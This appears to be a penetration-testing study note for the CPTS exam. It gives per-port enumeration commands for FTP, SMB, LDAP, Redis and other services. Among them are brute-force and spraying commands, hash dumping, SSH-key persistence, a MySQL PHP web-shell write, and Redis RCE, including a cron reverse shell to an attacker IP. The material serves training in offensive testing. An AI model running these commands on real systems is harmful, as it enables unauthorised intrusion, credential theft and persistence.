---
tags:
  - cpts
  - methodology
  - enumeration
  - nmap
  - service-enum
date: "2026-08-16"
status: complete
difficulty: intermediate
---

# 🔍 Phase 2 – Enumeration

> [!ABSTRACT] Goal
> For every live host, identify all open ports, services, versions, and misconfigurations. This phase feeds directly into exploitation — the more thorough, the better.

> [!CAUTION] The Golden Rule of Enumeration
> **⚠️ Complete enumeration of ALL hosts before pivoting to exploitation.** Use `-oN`, `-oX`, or `-oA` to save all scan output for your report.

---

## 📡 4.1 Port Scanning

> [!EXAMPLE] The 4-Step Nmap Methodology
> ```bash
> # STEP 1 – Fast full TCP scan (all 65535 ports) – run this first
> sudo nmap -Pn -p- --min-rate 5000 -oN tcp_all_ports.txt <IP>
> 
> # STEP 2 – Service/version + default scripts on discovered ports only
> sudo nmap -Pn -sC -sV -p <port,list> -oN tcp_services.txt <IP>
> 
> # STEP 3 – UDP scan of top 20 most common UDP ports
> sudo nmap -Pn -sU --top-ports 20 -oN udp_top20.txt <IP>
> 
> # STEP 4 – Aggressive scan (OS detection + traceroute + scripts) – use carefully
> sudo nmap -A -p <ports> -oN aggressive.txt <IP>
> ```

> [!EXAMPLE] Automated Scanning
> ```bash
> # Automated multi-scan tool – runs many nmap scans and web enum automatically
> autorecon <IP>           # Good for CTF/exam environments
> ```

---

## 🛠️ 4.2 Service Enumeration by Port/Protocol

### 📂 FTP – Port 21

> [!EXAMPLE] FTP Enumeration & Exploitation
> ```bash
> # Check for anonymous login (extremely common misconfiguration)
> ftp <IP>
> # Username: anonymous  Password: anonymous (or blank)
> 
> # Nmap scripts for FTP
> nmap -p 21 --script ftp-anon,ftp-syst,ftp-bounce <IP>
> 
> # If anonymous login works – list and download all files
> ftp <IP>
> > ls -la
> > get <filename>
> > mget *           # Download all files
> 
> # Brute force FTP credentials (only when authorised)
> hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://<IP>
> medusa -h <IP> -U users.txt -P pass.txt -M ftp
> 
> # lftp – more capable client with recursive download support
> lftp <IP>
> lftp> ls -la
> lftp> mirror .                              # Download entire FTP site recursively
> lftp> mirror --only-newer --parallel=3 .   # Faster parallel download
> 
> # wget recursive FTP download (anonymous)
> wget -r ftp://anonymous:anonymous@<IP>/
> wget --mirror ftp://anonymous:anonymous@<IP>/
> 
> # Check if write access is available (test for directory creation)
> ftp <IP>
> > mkdir pentest_write_test
> > rmdir pentest_write_test    # If both work – directory is writable!
> 
> # Toggle passive mode if connection hangs (firewall issue)
> > passive
> ```

> [!EXAMPLE] Metasploit & Known CVEs
> ```bash
> # Metasploit FTP auxiliary modules
> use auxiliary/scanner/ftp/ftp_version     # Detect version + banner
> use auxiliary/scanner/ftp/anonymous       # Check anonymous login
> use auxiliary/scanner/ftp/ftp_login       # Credential brute force
> 
> # vsftpd 2.3.4 backdoor (CVE-2011-2523) – opens shell on port 6200
> searchsploit vsftpd 2.3.4
> use exploit/unix/ftp/vsftpd_234_backdoor
> # After exploit triggers: nc -nv <IP> 6200
> 
> # ProFTPD 1.3.5 mod_copy RCE (CVE-2015-3306) – no auth required
> use exploit/unix/ftp/proftpd_133c_backdoor
> # Manual: SITE CPFR /etc/passwd  →  SITE CPTO /var/www/html/passwd.txt
> ```

> [!CHECK] 🎯 What to look for
> Config files, SSH keys, database dumps, credentials in plaintext, web app source code, writable directories (for planting web shells), backdoored FTP versions (vsftpd 2.3.4, ProFTPD 1.3.5).

### 📂 SSH – Port 22

> [!EXAMPLE] SSH Enumeration & Access
> ```bash
> # Banner grab – reveals SSH version (check for known CVEs)
> nc -nv <IP> 22
> ssh -v <IP>
> 
> # Check supported authentication methods
> ssh -o "PreferredAuthentications=none" <user>@<IP>
> 
> # Brute force (very slow – use targeted wordlists)
> hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://<IP> -t 4
> hydra -l <user> -P /usr/share/wordlists/rockyou.txt ssh://<IP>
> 
> # Connect with a private key
> ssh -i id_rsa <user>@<IP>
> chmod 600 id_rsa    # Fix permissions if key was found
> 
> # User enumeration (older OpenSSH versions)
> ssh-audit <IP>      # Also checks weak ciphers and host key issues
> 
> # Enumerate supported algorithms (check for weak ciphers like arcfour, 3des)
> nmap -p 22 --script ssh2-enum-algos <IP>
> nmap -p 22 --script ssh-auth-methods --script-args ssh.user=root <IP>
> 
> # Get server host key (useful for MITM detection)
> ssh-keyscan -t rsa,dsa,ecdsa,ed25519 <IP>
> ssh-keyscan -p 22 <IP> >> known_hosts
> ```

> [!EXAMPLE] Cracking Keys & Post-Exploitation
> ```bash
> # Crack a found private key (id_rsa) with john
> ssh2john id_rsa > id_rsa.hash
> john id_rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
> # OR with hashcat (mode 22921)
> hashcat -m 22921 id_rsa.hash /usr/share/wordlists/rockyou.txt
> 
> # Metasploit SSH user enumeration (timing-based, older OpenSSH)
> use auxiliary/scanner/ssh/ssh_enumusers
> set USER_FILE /usr/share/seclists/Usernames/Names/names.txt
> run
> 
> # netexec SSH – test credentials across subnet and run commands
> netexec ssh 192.168.1.0/24 -u users.txt -p passwords.txt
> netexec ssh <IP> -u <user> -p <pass> -x "id"     # Run command
> netexec ssh <IP> -u <user> -p <pass> -x "cat /etc/shadow"
> 
> # After foothold – analyse known_hosts for internal network mapping
> cat ~/.ssh/known_hosts
> cat ~/.ssh/authorized_keys           # Who else has access?
> ssh-keyscan -f known_hosts          # Scan all hosts found in known_hosts
> 
> # Post-exploitation: inject your public key for persistence
> echo "ssh-rsa AAAA[your-pub-key]" >> ~/.ssh/authorized_keys
> chmod 600 ~/.ssh/authorized_keys
> ```

> [!CHECK] 🎯 What to look for
> Weak SSH version (< 7.x), keyboard-interactive auth enabled, private keys exposed via other services, known_hosts revealing internal hosts, weak key passphrases, password auth enabled (allows brute force).

### 📂 SMTP – Port 25 / 465 / 587

> [!EXAMPLE] SMTP Enumeration & User Enum
> ```bash
> # Connect and manually enumerate (check VRFY and EXPN commands)
> nc -nv <IP> 25
> telnet <IP> 25
> # EHLO test.com   – lists supported extensions
> # VRFY root       – checks if user exists (often disabled)
> # EXPN list       – expands mailing list
> 
> # Automated user enumeration via VRFY/EXPN/RCPT
> smtp-user-enum -M VRFY -U /usr/share/wordlists/metasploit/unix_users.txt -t <IP>
> smtp-user-enum -M RCPT -U users.txt -t <IP> -D target.com
> 
> # Nmap scripts
> nmap -p 25 --script smtp-enum-users,smtp-commands,smtp-open-relay <IP>
> nmap -p 25 --script smtp-ntlm-info --script-args smtp.domain=<domain> <IP>  # Reveals internal domain info
> 
> # Metasploit SMTP modules
> use auxiliary/scanner/smtp/smtp_version
> use auxiliary/scanner/smtp/smtp_enum
> set USER_FILE /usr/share/seclists/Usernames/top-usernames-shortlist.txt
> ```

> [!EXAMPLE] Open Relay Testing & Sending
> ```bash
> # swaks – Swiss Army Knife for SMTP (send test emails, test auth)
> swaks --to test@<domain> --from attacker@evil.com --server <IP>
> swaks --to test@<domain> --from attacker@evil.com --server <IP> --auth LOGIN --auth-user admin --auth-password pass
> swaks --to test@<domain> --from attacker@evil.com --server <IP> --tls    # Test STARTTLS
> 
> # Manual open relay test (telnet / nc)
> nc -nv <IP> 25
> EHLO attacker.com
> MAIL FROM: <attacker@evil.com>
> RCPT TO: <victim@external.com>     # If 250 OK → open relay confirmed!
> DATA
> Subject: Test
> .
> QUIT
> 
> # Python quick relay test
> python3 -c "
> import smtplib
> s = smtplib.SMTP('<IP>', 25)
> s.sendmail('test@test.com', 'victim@target.com', 'Subject: Test\n\nBody')
> print('Sent!')
> s.quit()
> "
> ```

> [!EXAMPLE] POP3 / IMAP Enumeration
> ```bash
> # Enumerate POP3 / IMAP (if mail is accessible)
> nc -nv <IP> 110
> > USER admin
> > PASS password
> > LIST              # List emails
> > RETR 1           # Read email 1
> 
> nc -nv <IP> 143
> > a1 LOGIN admin password
> > a2 LIST "" "*"   # List folders
> > a3 SELECT INBOX
> > a4 FETCH 1 BODY[]
> ```

> [!CHECK] 🎯 What to look for
> Open relay (can be abused for phishing), user enumeration via VRFY/EXPN/RCPT, STARTTLS not enforced, NTLM info disclosure, credentials in transit, POP3/IMAP accessible without TLS.

### 📂 DNS – Port 53

> [!EXAMPLE] DNS Enumeration & Zone Transfers
> ```bash
> # Identify DNS server version (may reveal exploitable software)
> nmap -p 53 --script dns-nsid <IP>
> dig version.bind CHAOS TXT @<IP>
> 
> # Zone transfer – dumps entire DNS zone if misconfigured
> dig axfr @<IP> <domain>
> dnsrecon -d <domain> -n <IP> -t axfr
> 
> # Brute force subdomains
> dnsrecon -d <domain> -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -t brt
> 
> # Reverse DNS lookup
> dig -x <IP> @<IP>
> 
> # host command – quick lookups
> host -t A <domain>
> host -t MX <domain>
> host -t NS <domain>
> host -t axfr <domain> <nameserver>     # Zone transfer attempt
> host <IP>                              # Reverse lookup
> ```

> [!EXAMPLE] Advanced DNS Tools
> ```bash
> # amass – comprehensive passive + active subdomain enumeration
> amass enum -d <domain> -o amass_passive.txt
> amass enum -active -d <domain> -o amass_active.txt
> amass enum -d <domain> -src -ip -o amass_full.txt
> 
> # fierce – fast DNS host/subdomain brute force
> fierce --domain <domain>
> fierce --domain <domain> --wordlist /usr/share/seclists/Discovery/DNS/fierce-hostlist.txt
> 
> # sublist3r – multi-source passive subdomain enumeration
> sublist3r -d <domain> -o sublist3r_out.txt
> sublist3r -d <domain> -b -p 80,443    # With bruteforce enabled
> 
> # dnsx – fast DNS resolution and validation
> cat subdomains.txt | dnsx -resp -o resolved.txt
> dnsx -d <domain> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -o dnsx_out.txt
> 
> # dnsrecon full scan modes
> dnsrecon -d <domain> -t std            # Standard enumeration
> dnsrecon -d <domain> -t rvl           # Reverse lookup of IP range
> dnsrecon -d <domain> -t zonewalk      # DNSSEC zone walk
> dnsrecon -d <domain> -t srv           # SRV record enumeration
> ```

> [!EXAMPLE] DNS Misconfiguration Checks
> ```bash
> # Check for DNS cache snooping (tells you what sites users have visited)
> nmap -p 53 --script dns-cache-snoop --script-args dns-cache-snoop.mode=timed <IP>
> 
> # Check if recursive queries allowed (DNS amplification risk)
> nmap -p 53 --script dns-recursion <IP>
> dig @<IP> google.com                   # If this works, recursion is open
> ```

> [!CHECK] 🎯 What to look for
> Zone transfer allowed (critical finding), internal hostnames revealed, wildcard DNS records, recursive queries allowed (amplification), DNS cache snooping, SRV records exposing internal services.

### 📂 HTTP/HTTPS – Ports 80 / 443 / 8080 / 8443

> [!EXAMPLE] Fingerprinting & Directory Bruteforcing
> ```bash
> # Fingerprint the web server and technologies
> whatweb http://<IP>
> curl -I http://<IP>          # Check response headers (Server, X-Powered-By)
> 
> # Directory and file bruteforce – most important web recon step
> gobuster dir -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,html,txt,bak -o gobuster.txt
> ffuf -u http://<IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -o ffuf.txt
> feroxbuster -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/common.txt
> dirsearch -u http://<IP> -e php,html,js,txt,bak,zip,sql -o dirsearch_out.txt
> dirsearch -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/common.txt
> 
> # wfuzz – highly flexible fuzzer (filter by response codes/size)
> wfuzz -c -w /usr/share/seclists/Discovery/Web-Content/common.txt --hc 404 http://<IP>/FUZZ
> wfuzz -c -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt --hc 404,403 http://<IP>/FUZZ
> 
> # Check for virtual hosts (different sites on same IP)
> gobuster vhost -u http://<IP> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
> ```

> [!EXAMPLE] Spiders, Scanners & WAF Detection
> ```bash
> # Nikto – web vulnerability scanner (noisy but comprehensive)
> nikto -h http://<IP> -o nikto.txt
> 
> # Spider the site for all links and endpoints
> gospider -s http://<IP> -o gospider_out/
> hakrawler -url http://<IP> -depth 3
> 
> # eyewitness – screenshot web interfaces (great for large scopes)
> eyewitness --web -f urls.txt --no-prompt
> eyewitness --web --single http://<IP>
> 
> # Identify WAF (Web Application Firewall) – changes your attack approach
> wafw00f http://<IP>
> nmap -p 80,443 --script http-waf-detect <IP>
> ```

> [!EXAMPLE] Sensitive Files, Repos & Configs
> ```bash
> # Check for sensitive files that are commonly exposed
> curl http://<IP>/.git/HEAD        # Exposed .git repo
> curl http://<IP>/.env             # Environment file with credentials
> curl http://<IP>/backup.zip       # Backup archives
> curl http://<IP>/phpinfo.php      # PHP configuration dump
> 
> # Check for exposed .svn, .hg repositories
> curl http://<IP>/.svn/entries
> curl http://<IP>/.hg/store/00manifest.i
> 
> # git-dumper – extract source code from exposed .git directory
> git-dumper http://<IP>/.git ./git_dump
> cd git_dump && git log --oneline    # Check commit history for credentials
> git diff HEAD~1                     # See what changed in last commit
> 
> # Scan for common backup and config files
> for f in .env .env.backup .env.local config.php config.bak wp-config.php.bak \
>          database.php settings.php application.properties web.config.bak; do
>   code=$(curl -so /dev/null -w "%{http_code}" http://<IP>/$f)
>   [[ $code != 404 ]] && echo "[!] Found: $f (HTTP $code)"
> done
> ```

> [!EXAMPLE] HTTP Methods, Headers & Misc
> ```bash
> # Check HTTP methods (PUT = potential file upload, DELETE = destructive)
> curl -X OPTIONS http://<IP>/ -v
> nmap -p 80,443 --script http-methods <IP>
> 
> # HTTP TRACE enabled check (XST – Cross Site Tracing)
> curl -X TRACE http://<IP>/ -v
> 
> # Check security headers (each missing header = potential finding)
> curl -sI http://<IP> | grep -iE 'X-Frame-Options|X-XSS-Protection|Content-Security-Policy|Strict-Transport|X-Content-Type|Referrer-Policy'
> 
> # Check for HTTP to HTTPS redirect issues and mixed content
> curl -Lv http://<IP> 2>&1 | grep -i location
> 
> # Shodan/Censys lookup (passive, no direct traffic)
> curl "https://internetdb.shodan.io/<IP>"
> ```

> [!CHECK] 🎯 What to look for
> Admin panels, backup files, .git/.svn repositories with source code, login forms, API endpoints, default credentials, version disclosure, WAF presence (affects attack strategy), HTTP TRACE enabled, missing security headers, PUT method enabled (file upload), exposed config/env files.

### 📂 SMB – Ports 139 / 445

> [!EXAMPLE] SMB Enumeration & Share Access
> ```bash
> # Check SMB version and signing (signing disabled = relay attacks possible)
> nmap -p 139,445 --script smb-security-mode,smb2-security-mode,smb-vuln* <IP>
> 
> # List shares (null session – no credentials)
> smbclient -L //<IP>/ -N
> smbmap -H <IP>
> 
> # Authenticated share listing
> smbclient -L //<IP>/ -U <user>%<pass>
> smbmap -H <IP> -u <user> -p <pass>
> 
> # Connect to a share and browse
> smbclient //<IP>/<sharename> -N
> > ls
> > get <file>
> > put <file>
> 
> # Comprehensive SMB enumeration (users, groups, shares, policies)
> enum4linux-ng -A <IP> | tee enum4linux.txt
> 
> # Check for EternalBlue (MS17-010) & MS08-067 vulnerabilities
> nmap -p 445 --script smb-vuln-ms17-010 <IP>
> nmap -p 445 --script smb-vuln-ms08-067 <IP>
> ```

> [!EXAMPLE] rpcclient & SID Enumeration
> ```bash
> # rpcclient – enumerate users and domain info (null session)
> rpcclient -U "" -N <IP>
> > srvinfo           # Server info
> > enumdomusers      # List domain users
> > enumdomgroups     # List domain groups
> > querydominfo      # Domain info
> > netshareenum      # List shares
> > queryuser 0x3e8  # Query specific user by RID
> > querygroupmem 0x200   # Query group members
> > getdompwinfo      # Password policy (length, complexity, lockout)
> > enumprinters      # Enumerate printers (often overlooked)
> 
> # SID enumeration via lookupsid
> impacket-lookupsid <domain>/<user>:<pass>@<IP>     # Brute force user RIDs
> impacket-lookupsid anonymous@<IP>                   # No creds (null session)
> ```

> [!EXAMPLE] NetExec (CrackMapExec) & SMBMap
> ```bash
> # netexec (formerly crackmapexec) – Swiss Army Knife for SMB
> netexec smb <IP> -u '' -p ''                       # Null session test
> netexec smb <IP> -u 'guest' -p ''                  # Guest account test
> netexec smb <IP> -u <user> -p <pass>               # Authenticated check
> netexec smb <IP> -u <user> -p <pass> --shares      # List shares with permissions
> netexec smb <IP> -u <user> -p <pass> --users       # Enumerate domain users
> netexec smb <IP> -u <user> -p <pass> --groups      # Enumerate groups
> netexec smb <IP> -u <user> -p <pass> --pass-pol    # Password & lockout policy
> netexec smb <IP> -u <user> -p <pass> --sam         # Dump SAM hashes (needs admin)
> netexec smb <IP> -u <user> -p <pass> --lsa         # Dump LSA secrets
> netexec smb <IP> -u <user> -p <pass> -x 'whoami'  # Remote command execution
> netexec smb 192.168.1.0/24 -u <user> -p <pass>    # Spray credentials across subnet
> 
> # Spider/search shares for interesting files
> netexec smb <IP> -u <user> -p <pass> -M spider_plus -o READ_ONLY=true
> 
> # Check SMB signing (disabled = NTLM relay attacks possible)
> netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt
> 
> # smbmap – recursive listing and access check
> smbmap -H <IP> -u <user> -p <pass> -R             # Recursive share listing
> smbmap -H <IP> -u <user> -p <pass> -r <share>     # List specific share contents
> smbmap -H <IP> -u <user> -p <pass> --download '<share>\file.txt'
> smbmap -H <IP> -u <user> -p <pass> --upload '/local/shell.php' '<share>\shell.php'
> ```

> [!EXAMPLE] GPP (Group Policy Preferences) Passwords
> ```bash
> # Check for GPP passwords – cpassword field
> # Found in: \\<DC>\SYSVOL\<domain>\Policies\...\Groups.xml
> smbclient //<IP>/SYSVOL -U <user>%<pass>
> > recurse ON
> > prompt OFF
> > mget *             # Download all SYSVOL files
> 
> # Search for cpassword:
> grep -ri "cpassword" ./sysvol_dump/
> 
> # Decrypt found cpassword:
> gpp-decrypt <cpassword_value>
> ```

> [!CHECK] 🎯 What to look for
> Null/guest session access, writable shares (file planting), sensitive files (configs, backups, scripts), EternalBlue MS17-010, MS08-067, SMB signing disabled (enables relay), GPP cpassword, SYSVOL readable.

### 📂 LDAP – Ports 389 / 636 / 3268 / 3269

> [!EXAMPLE] LDAP Enumeration & NetExec
> ```bash
> # Null bind enumeration (no credentials needed if misconfigured)
> ldapsearch -x -H ldap://<IP> -s base namingcontexts
> ldapsearch -x -H ldap://<IP> -b "dc=<domain>,dc=<tld>" "(objectClass=*)"
> 
> # Enumerate users
> ldapsearch -x -H ldap://<IP> -b "dc=<domain>,dc=<tld>" "(objectClass=user)" sAMAccountName
> 
> # windapsearch – more convenient LDAP enumeration tool
> python3 windapsearch.py --dc-ip <IP> -d <domain> --users
> python3 windapsearch.py --dc-ip <IP> -d <domain> --groups
> python3 windapsearch.py --dc-ip <IP> -d <domain> --da   # Domain admins
> 
> # Nmap
> nmap -p 389 --script ldap-search,ldap-rootdse <IP>
> 
> # netexec LDAP – fast authenticated enumeration
> netexec ldap <IP> -u '' -p ''                                   # Anonymous bind
> netexec ldap <IP> -u <user> -p <pass>                           # Test auth
> netexec ldap <IP> -u <user> -p <pass> --users                   # All users
> netexec ldap <IP> -u <user> -p <pass> --groups                  # All groups
> netexec ldap <IP> -u <user> -p <pass> --computers               # All computers
> netexec ldap <IP> -u <user> -p <pass> --password-not-required   # AS-REP roastable users
> netexec ldap <IP> -u <user> -p <pass> --admin-count             # AdminCount=1 (high value targets)
> netexec ldap <IP> -u <user> -p <pass> --trusted-for-delegation  # Unconstrained delegation
> netexec ldap <IP> -u <user> -p <pass> --get-sid                 # Domain SID
> netexec ldap <IP> -u <user> -p <pass> -M laps                  # LAPS passwords
> netexec ldap <IP> -u <user> -p <pass> -M adcs                  # AD Certificate Services
> ```

> [!EXAMPLE] Advanced LDAP Queries
> ```bash
> # CRITICAL: Search for passwords stored in description fields (very common!)
> ldapsearch -x -H ldap://<IP> -D "<user>@<domain>" -w <pass> \
>   -b "DC=<domain>,DC=<tld>" "(objectClass=user)" sAMAccountName description | \
>   grep -A1 'description'
> 
> # Search for all objects with specific attribute
> ldapsearch -x -H ldap://<IP> -D "<user>@<domain>" -w <pass> \
>   -b "DC=<domain>,DC=<tld>" "(userPassword=*)" sAMAccountName userPassword
> 
> # Enumerate computers and their OS versions
> ldapsearch -x -H ldap://<IP> -D "<user>@<domain>" -w <pass> \
>   -b "DC=<domain>,DC=<tld>" "(objectClass=computer)" name operatingSystem operatingSystemVersion
> 
> # Find all members of Domain Admins
> ldapsearch -x -H ldap://<IP> -D "<user>@<domain>" -w <pass> \
>   -b "DC=<domain>,DC=<tld>" "(memberOf=CN=Domain Admins,CN=Users,DC=<domain>,DC=<tld>)" sAMAccountName
> 
> # LDAP relay attack (if LDAP signing not enforced)
> # ntlmrelayx → LDAP: add user to Domain Admins
> ntlmrelayx.py -t ldap://<DC-IP> --escalate-user <low-priv-user>
> ```

> [!CHECK] 🎯 What to look for
> Anonymous bind allowed, user account descriptions containing passwords (extremely common!), accounts without pre-auth (AS-REP roastable), unconstrained delegation, LAPS passwords readable, LDAP signing not enforced (relay attack).

### 📂 Kerberos – Port 88

> [!EXAMPLE] Kerberos Enumeration
> ```bash
> # User enumeration via AS-REQ (no credentials required)
> kerbrute userenum --dc <IP> -d <domain> /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
> 
> # Password spray (be careful – may lock accounts)
> kerbrute passwordspray --dc <IP> -d <domain> users.txt '<Password123>'
> 
> # Nmap user enumeration script
> nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='<DOMAIN>' <IP>
> ```

> [!CHECK] 🎯 What to look for
> Valid usernames (for further attacks), accounts without pre-auth required (AS-REP roastable).

### 📂 RPC – Ports 111 / 135

> [!EXAMPLE] RPC Enumeration
> ```bash
> # List available RPC services
> rpcinfo -p <IP>
> 
> # Windows RPC – null session
> rpcclient -U "" -N <IP>
> 
> # Inside rpcclient shell
> # srvinfo           # OS and server info
> # enumdomusers      # List users with RIDs
> # enumdomgroups     # List groups
> # querygroup 0x200  # Query specific group
> # querydominfo      # Domain info
> # netshareenum      # Shares
> # getdompwinfo      # Password policy
> ```

### 📂 SNMP – Port 161 (UDP)

> [!EXAMPLE] SNMP Enumeration
> ```bash
> # Community string bruteforce (default: public, private, manager)
> onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <IP>
> 
> # Full SNMP walk – dumps all OID data
> snmpwalk -v1 -c public <IP>
> snmpwalk -v2c -c public <IP>
> 
> # Targeted SNMP queries
> snmpwalk -v1 -c public <IP> 1.3.6.1.4.1.77.1.2.25   # Windows users
> snmpwalk -v1 -c public <IP> 1.3.6.1.2.1.25.4.2.1.2  # Running processes
> snmpwalk -v1 -c public <IP> 1.3.6.1.2.1.6.13.1.3    # Open TCP ports
> 
> # snmp-check – human-readable SNMP output
> snmp-check <IP>
> 
> # Nmap
> nmap -sU -p 161 --script snmp-brute,snmp-info,snmp-sysdescr <IP>
> ```

> [!CHECK] 🎯 What to look for
> Community strings, usernames, running processes, network interfaces, installed software.

### 📂 NFS – Ports 111 / 2049

> [!EXAMPLE] NFS Enumeration & Mounting
> ```bash
> # List NFS exports (no credentials needed)
> showmount -e <IP>
> 
> # Nmap scripts
> nmap -p 111,2049 --script nfs-ls,nfs-showmount,nfs-statfs <IP>
> 
> # Mount NFS share
> sudo mkdir /mnt/nfs
> sudo mount -t nfs <IP>:/share /mnt/nfs -o nolock
> ls -la /mnt/nfs
> 
> # Check for no_root_squash (allows root access from client)
> cat /etc/exports     # On target if accessible
> ```

> [!CHECK] 🎯 What to look for
> World-readable exports, `no_root_squash` misconfig, SSH keys, sensitive files, ability to write files.

### 📂 MSSQL – Port 1433

> [!EXAMPLE] MSSQL Enumeration & RCE
> ```bash
> # Nmap enumeration
> nmap -p 1433 --script ms-sql-info,ms-sql-config,ms-sql-empty-password,ms-sql-ntlm-info <IP>
> 
> # Connect with credentials (Impacket)
> mssqlclient.py <DOMAIN>/<user>:<pass>@<IP> -windows-auth
> mssqlclient.py <user>:<pass>@<IP>
> 
> # Inside mssqlclient shell
> # SQL> SELECT @@version;          # MSSQL version
> # SQL> SELECT name FROM master..sysdatabases;   # List DBs
> # SQL> USE <db>; SELECT name FROM sysobjects WHERE xtype='U';  # Tables
> # SQL> EXEC xp_cmdshell 'whoami'; # RCE if enabled
> # SQL> EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; # Enable xp_cmdshell
> 
> # Brute force
> nmap -p 1433 --script ms-sql-brute --script-args userdb=users.txt,passdb=pass.txt <IP>
> ```

> [!CHECK] 🎯 What to look for
> Empty SA password, `xp_cmdshell` enabled (= RCE), linked servers, cleartext credentials in DB.

### 📂 MySQL – Port 3306

> [!EXAMPLE] MySQL Enumeration & Exploitation
> ```bash
> # Nmap enumeration
> nmap -p 3306 --script mysql-info,mysql-enum,mysql-empty-password,mysql-databases <IP>
> 
> # Connect
> mysql -h <IP> -u root -p
> mysql -h <IP> -u root      # Try with no password
> ```
> ```sql
> -- Inside MySQL
> SHOW DATABASES;
> USE <db>;
> SHOW TABLES;
> SELECT * FROM users;
> SELECT user,password FROM mysql.user;   -- Dump credentials
> SELECT load_file('/etc/passwd');        -- Read files (if FILE privilege)
> SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';  -- Write shell
> ```

> [!CHECK] 🎯 What to look for
> Blank root password, FILE privilege (file read/write), credentials in application databases.

### 📂 PostgreSQL – Port 5432

> [!EXAMPLE] PostgreSQL Enumeration & RCE
> ```bash
> # Nmap
> nmap -p 5432 --script pgsql-brute <IP>
> 
> # Connect
> psql -h <IP> -U postgres
> psql -h <IP> -U <user> -d <database>
> ```
> ```sql
> -- Inside psql
> \l                          -- List databases
> \c <database>               -- Connect to DB
> \dt                         -- List tables
> SELECT * FROM users;
> COPY cmd_exec FROM PROGRAM 'id';   -- RCE via COPY (superuser only)
> ```

### 📂 RDP – Port 3389

> [!EXAMPLE] RDP Enumeration & Access
> ```bash
> # Nmap enumeration
> nmap -p 3389 --script rdp-enum-encryption,rdp-vuln-ms12-020 <IP>
> 
> # Screenshot login screen without credentials
> xfreerdp /v:<IP> /cert-ignore
> 
> # Connect with credentials
> xfreerdp /v:<IP> /u:<user> /p:<pass> /cert-ignore
> rdesktop -u <user> -p <pass> <IP>
> 
> # Brute force
> crowbar -b rdp -s <IP>/32 -u <user> -C /usr/share/wordlists/rockyou.txt
> hydra -l <user> -P pass.txt rdp://<IP>
> 
> # BlueKeep check (CVE-2019-0708)
> nmap -p 3389 --script rdp-vuln-ms12-020 <IP>
> ```

> [!CHECK] 🎯 What to look for
> BlueKeep/DejaBlue vulnerabilities, NLA disabled, weak credentials.

### 📂 WinRM – Ports 5985 / 5986

> [!EXAMPLE] WinRM Enumeration & Access
> ```bash
> # Test if WinRM is accessible
> curl http://<IP>:5985/wsman
> nmap -p 5985,5986 <IP>
> 
> # Connect with credentials
> evil-winrm -i <IP> -u <user> -p <pass>
> evil-winrm -i <IP> -u <user> -H <NTLM-hash>    # Pass the hash
> evil-winrm -i <IP> -u <user> -p <pass> -s /path/to/scripts/    # Load PS scripts
> 
> # Inside evil-winrm
> # > upload <local_file>
> # > download <remote_file>
> # > Invoke-BloodHound -CollectionMethod All   # If BloodHound PS loaded
> ```

### 📂 TFTP – Port 69 (UDP)

> [!EXAMPLE] TFTP Enumeration
> ```bash
> # TFTP (Trivial FTP – no auth) – commonly exposes configs on network devices
> nmap -sU -p 69 --script tftp-enum <IP>
> tftp <IP>
> # > get <filename>
> # > put <filename>
> ```

### 📂 VoIP / SIP – Port 5060

> [!EXAMPLE] SIP Enumeration
> ```bash
> # Enumerate SIP endpoints and users
> svmap <IP>               # SIPVicious – scan SIP devices
> svwar -e100-999 <IP>     # Enumerate SIP extensions
> svcrack -u 100 -d /usr/share/wordlists/rockyou.txt <IP>   # Crack SIP auth
> 
> nmap -sU -p 5060 --script sip-enum-users,sip-methods <IP>
> ```

### 📂 Redis – Port 6379

> [!EXAMPLE] Redis Enumeration & RCE
> ```bash
> # Check for unauthenticated access (very common misconfiguration)
> redis-cli -h <IP>
> redis-cli -h <IP> ping                      # Should return PONG if accessible
> 
> # Authenticated Redis (if password required)
> redis-cli -h <IP> -a <password>
> redis-cli -h <IP> AUTH <password>
> 
> # Nmap
> nmap -p 6379 --script redis-info <IP>
> 
> # Brute force Redis password
> hydra -P /usr/share/wordlists/rockyou.txt redis://<IP>
> ```
> ```bash
> # Basic enumeration (inside redis-cli)
> INFO                                         # Server info, version, OS
> INFO server
> INFO clients
> CONFIG GET *                                 # Dump all config (inc. passwords!)
> CONFIG GET dir                               # Working directory
> CONFIG GET dbfilename                        # DB filename
> KEYS *                                       # List all keys (careful on prod)
> DBSIZE                                       # Number of keys in current DB
> SELECT 1                                     # Switch to DB index 1 (0-15)
> 
> # Read specific keys
> TYPE <key>
> GET <key>                    # String value
> LRANGE <key> 0 -1            # List all values in a list
> HGETALL <key>                # All fields in a hash
> SMEMBERS <key>               # All members of a set
> ```

> [!EXAMPLE] Redis RCE Vectors
> ```bash
> # Redis RCE via SSH key injection (if server runs as root)
> # 1. Generate SSH key pair
> ssh-keygen -t rsa -f redis_key -N ""
> # 2. Write public key to Redis
> redis-cli -h <IP> SET ssh_key "\n\n$(cat redis_key.pub)\n\n"
> redis-cli -h <IP> CONFIG SET dir /root/.ssh
> redis-cli -h <IP> CONFIG SET dbfilename authorized_keys
> redis-cli -h <IP> BGSAVE
> # 3. SSH in with private key
> ssh -i redis_key root@<IP>
> 
> # Redis RCE via cron job (if writable /var/spool/cron)
> redis-cli -h <IP> SET cron "\n\n* * * * * bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1\n\n"
> redis-cli -h <IP> CONFIG SET dir /var/spool/cron/crontabs
> redis-cli -h <IP> CONFIG SET dbfilename root
> redis-cli -h <IP> BGSAVE
> 
> # Redis RCE via webshell (if web root is writable)
